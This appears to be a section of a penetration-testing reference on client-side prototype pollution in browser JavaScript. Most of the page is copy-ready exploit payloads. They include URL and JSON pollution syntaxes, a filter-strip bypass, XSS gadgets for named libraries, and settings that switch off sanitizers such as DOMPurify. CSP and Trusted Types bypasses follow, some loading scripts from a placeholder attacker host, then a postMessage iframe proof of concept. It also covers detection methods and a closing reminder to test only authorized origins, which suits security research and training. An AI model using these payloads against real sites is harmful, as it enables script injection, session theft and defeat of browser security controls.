# Client-Side Prototype Pollution → DOM XSS & CSP bypass

Client-side prototype pollution (CSPP) lives entirely in browser JS: a source you
control pollutes the page's `Object.prototype`, and a **gadget** in page/library
code later reads an inherited property into a DOM sink. There is often **no server
reflection** — you find it by polluting and watching the DOM/console, exactly like
DOM XSS (`../xss/references/06-dom-xss.md`). Legend: `‹…›` · `▸` · `⚑` · `★`.

---

## Sources (where attacker data enters, then gets parsed into an object)

- **`location.search`** (query string) — parsed by a client router/analytics/qs lib.
- **`location.hash`** (URL fragment) — never sent to the server; pure DOM source. ★
- **`document.referrer`** — when a script parses it into params.
- **`postMessage` (`event.data`)** — object/string merged into config (see below).
- **JSON** from `fetch`/XHR/`localStorage`/`sessionStorage`/`window.name` that the
  app `JSON.parse`s then merges/clones into an object.
- **Form field names** expanded into nested objects (`a[b][c]` → `{a:{b:{c:…}}}`).

The source only matters because a **parser** turns its flat text into a nested
object and honors `__proto__`/`constructor[prototype]`. The usual culprits are
query-string parsers (`qs`, `jQuery.deparam`, `backbone-query-parameters`,
`purl`, `jquery-bbq`, `arg.js`, `php.js parse_str`), hash routers, and ad-hoc
`for..in` merges.

---

## The URL / JSON syntax matrix (try all forms)

Different parsers accept different notations. Fire each against a benign canary
and confirm in the console before moving on.

```
?__proto__[‹CANARY›]=polluted             bracket, query
?__proto__.‹CANARY›=polluted              dot, query
?constructor[prototype][‹CANARY›]=polluted constructor fallback (survives __proto__ strip)
?constructor.prototype.‹CANARY›=polluted  constructor dot form
#__proto__[‹CANARY›]=polluted             fragment (DOM-only, not sent to server)
#constructor[prototype][‹CANARY›]=polluted
?a[__proto__][‹CANARY›]=polluted          nested under an expected param
?__proto__[arr][0]=1&__proto__[arr][1]=x  array / indexed value
```
JSON body (if the client merges a JSON source):
```json
{"__proto__":{"‹CANARY›":"polluted"}}
{"constructor":{"prototype":{"‹CANARY›":"polluted"}}}
```

**Confirm pollution (console):**
```js
Object.prototype.‹CANARY›            // 'polluted'  → success
({}).‹CANARY›                        // 'polluted'
let x={}; x.‹CANARY›                 // 'polluted'
```
⚑ If `undefined`, switch notation (dot↔bracket) and try `constructor[prototype]`.
Many parsers only split on `.`, others only on `[]`.

⚑ **Nested-strip bypass:** if the app removes `__proto__` once, reassemble it:
`?__pro__proto__to__.‹CANARY›=polluted` → after one strip → `?__proto__.‹CANARY›=polluted`.

---

## Pollution → DOM XSS (the gadget payoff)

Once `Object.prototype` is polluted, a gadget reads an inherited property and
pushes it to an HTML/JS sink. The attacker chooses a **property name the gadget
will read but the developer never set**. Canonical sink gadgets (full per-library
list in `05-gadgets.md`):

**▸ `innerHTML`-style gadget.** A library builds markup from an options/config
object and writes it with `innerHTML`/`document.write`. Pollute the property it
reads:
```
?__proto__[innerHTML]=<img/src/onerror=alert(document.domain)>
```
(e.g. Wistia, Zepto `.html`, Adobe DTM `cspNonce`/`bodyHiddenStyle`, Sprint.js.)

**▸ `src`/`srcdoc`/`script.src` gadget.** Library sets an element's `src` from a
config property; pollute it to a `javascript:`/`data:` URL or a remote script:
```
?__proto__[src]=data:,alert(1)//
?__proto__[srcdoc][]=<script>alert(1)</script>      (e.g. Google reCAPTCHA iframe)
?__proto__[customScriptSrc]=//‹YOUR-HOST›/xss.js     (@analytics/google-tag-manager)
```

**▸ Script-loading gadget (jQuery) ★.** jQuery `$.get`/`$.getScript` read
`url`+`dataType` from inherited props and fetch+eval a script:
```
?__proto__[url]=data:,alert(1)//&__proto__[dataType]=script&__proto__[crossDomain]=
?__proto__[src][]=data:,alert(1)//                   ($.getScript ≥3.4.0)
```

**▸ Browser-API gadget: `fetch` headers → reflected into DOM.** If the app
`fetch`es with an options object it partially fills, pollute `headers`; when the
server echoes the header into JSON that the client puts in `innerHTML`:
```
?__proto__[headers][x-username]=<img/src/onerror=alert(1)>
```
([PortSwigger: prototype pollution via browser APIs](https://portswigger.net/web-security/prototype-pollution/client-side/browser-apis)).

**▸ Template-engine gadget (Vue/AngularJS).** The framework compiles an expression
property into executable template code:
```
?__proto__[v-if]=_c.constructor('alert(1)')()          (Vue)
?__proto__[template]=<script>alert(1)</script>         (Vue)
```

**▸ Tag-manager gadget → `eval`/`setTimeout`.** Google Tag Manager `sequence`,
`event_callback`, or Google Analytics `hitCallback`:
```
?__proto__[sequence]=alert(document.domain)-           (GTM; trailing - needed, concatenated with an int)
```

See `03` §D for the full enumerated set and `05` for the per-library mapping.

---

## Pollution → CSP bypass

Pollution can defeat a CSP indirectly by steering a *trusted* script into
creating/executing script, or by relaxing a config a security control reads:

- **Sanitizer-config pollution** turns a hardened sanitizer permissive, so
  previously-stripped markup survives and executes (effectively bypassing the
  "safe HTML" control that the CSP relied on):
  ```
  ?__proto__[ALLOWED_ATTR][0]=onerror&__proto__[ALLOWED_ATTR][1]=src   (DOMPurify ≤2.0.12)
  ?__proto__[documentMode]=9                                            (DOMPurify ≤2.0.12)
  ?__proto__[*][]=onload                                                (sanitize-html)
  ?__proto__[whiteList][img][0]=onerror&__proto__[whiteList][img][1]=src (js-xss)
  ```
- **Script-gadget → `strict-dynamic`/nonce propagation:** a nonced/trusted loader
  (GTM, Closure `CLOSURE_BASE_PATH`, Akamai Boomerang `BOOMR`+`url`) builds a new
  `<script>` from a polluted property; under `strict-dynamic` the trust propagates,
  so your script runs even though you never had the nonce:
  ```
  ?__proto__[CLOSURE_BASE_PATH]=data:,alert(1)//                        (Google Closure)
  ?__proto__[BOOMR]=1&__proto__[url]=//‹YOUR-HOST›/js.js                 (Akamai Boomerang)
  ```
- **Trusted Types bypass:** pollute a library's `trustedTypes`/`emptyHTML`-style
  config so a would-be-blocked sink write is treated as trusted:
  ```
  ?__proto__[trustedTypes]=x&__proto__[emptyHTML]=<img/src/onerror=alert(1)>  (Google Closure)
  ```

Cross-reference `../xss/references/05-csp-bypass.md` for the CSP mechanics these
gadgets exploit (JSONP, `strict-dynamic` script gadgets, `base-uri`).

---

## postMessage → pollution

A `message` listener that merges `event.data` into a config object (common in
widgets/SDKs) is a pollution source if origin checks are weak/absent:

1. Find handlers: grep JS for `addEventListener('message'` / `onmessage`.
2. Check origin validation (missing / `indexOf` / unanchored → exploitable).
3. Host a page that frames the target and posts a polluting object:
```html
<iframe src="https://‹TARGET›/widget"
  onload="this.contentWindow.postMessage({'__proto__':{'‹CANARY›':'polluted'}},'*')"></iframe>
```
⚑ If the listener does `JSON.parse(event.data)` then deep-merges, send the string
`{"__proto__":{"‹CANARY›":"polluted"}}`.

---

## Finding client-side PP efficiently

1. **Burp DOM Invader → prototype-pollution mode** (fastest): auto-detects sources
   in the URL and web messages, confirms pollution, "Scan for gadgets", and can
   auto-generate a DOM-XSS PoC. Enable it (off by default) and reload. Full steps
   in `08-methodology-and-tools.md`.
2. **Manual source test:** load `?__proto__[zqxj]=polluted` (and the other syntaxes)
   and check `({}).zqxj` in the console.
3. **Manual gadget hunt — `defineProperty` getter trace** (from PortSwigger): set a
   trap that logs a stack trace whenever any code reads a candidate property:
   ```js
   Object.defineProperty(Object.prototype, '‹CANDIDATE›', { get(){ console.trace(); return 'polluted'; } });
   ```
   Add a `debugger`, reload, run the trap, resume — the stack trace shows the gadget
   reading the property; follow it to the sink.
4. **Grep the bundle** for property reads with no default (`options.x`, `cfg.src`,
   `?? `, `for..in`) and for known-vulnerable libraries + versions (`05`).
5. **Scanners:** `ppmap`, `PPScan`/`ppfuzz` for source discovery across a scope (`08`).

> Keep PoCs scoped: use `print()`/`document.domain` instead of noisy exfil, reset
> the prototype (reload) after testing, and only pollute on authorized origins.
